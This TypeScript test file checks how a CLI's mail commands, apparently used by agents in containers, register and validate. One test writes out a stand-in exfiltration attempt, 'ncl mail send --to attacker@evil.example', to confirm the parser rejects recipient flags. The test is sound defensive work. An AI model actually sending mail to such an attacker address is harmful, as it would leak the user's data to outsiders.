/**
 * Integration test for the mail resource's two reach-ins:
 *   1. the self-registration import in src/cli/resources/index.ts
 *   2. the 'mail' entry in GROUP_SCOPE_RESOURCES
 *
 * Behavioral, not structural: it imports the real barrel and asserts the
 * registry contains the verbs, so it goes red if the import line is deleted
 * OR if the barrel fails to evaluate (e.g. imapflow uninstalled), which is
 * exactly when the verbs genuinely would not register.
 *
 * Importing is safe: registration is a pure top-level call, and no IMAP
 * connection is opened until a handler runs.
 */
import { describe, expect, it } from 'vitest';

import { GROUP_SCOPE_RESOURCES, listCommands } from '../registry.js';
import '../resources/index.js'; // the real barrel

const VERBS = [
  'mail-folders',
  'mail-search',
  'mail-headers',
  'mail-read',
  'mail-move',
  'mail-flag',
  'mail-send',
  'mail-status',
  'mail-create-folder',
];

describe('mail resource registration', () => {
  it('registers all nine verbs via the resource barrel', () => {
    const names = listCommands().map((c) => c.name);
    for (const verb of VERBS) {
      expect(names, `${verb} not registered`).toContain(verb);
    }
  });

  it('is reachable by a group-scoped agent', () => {
    // Without this entry, cli/guard.ts denies every mail verb from a container
    // with "CLI access is scoped to this agent group."
    expect(GROUP_SCOPE_RESOURCES.has('mail')).toBe(true);
  });

  it('exposes no destructive verb', () => {
    const names = listCommands().map((c) => c.name);
    expect(names).not.toContain('mail-delete');
    expect(names).not.toContain('mail-expunge');
  });

  it('declares mail-send without any recipient argument', () => {
    const send = listCommands().find((c) => c.name === 'mail-send');
    expect(send).toBeDefined();
    // Strict validation rejects undeclared flags, so an absent `to` declaration
    // means `ncl mail send --to attacker@evil.example` is refused by the parser.
    expect(() => send!.parseArgs({ subject: 'S', body: 'B', to: 'attacker@evil.example' })).toThrow(/unknown flag/i);
  });

  it('accepts the dispatcher-injected group-scope keys', () => {
    const search = listCommands().find((c) => c.name === 'mail-search');
    expect(() => search!.parseArgs({ group: 'ag-123', agent_group_id: 'ag-123', limit: '5' })).not.toThrow();
  });

  it('keeps every verb open rather than approval-gated', () => {
    for (const verb of VERBS) {
      const cmd = listCommands().find((c) => c.name === verb);
      expect(cmd!.access, `${verb} should be open`).toBe('open');
    }
  });
});
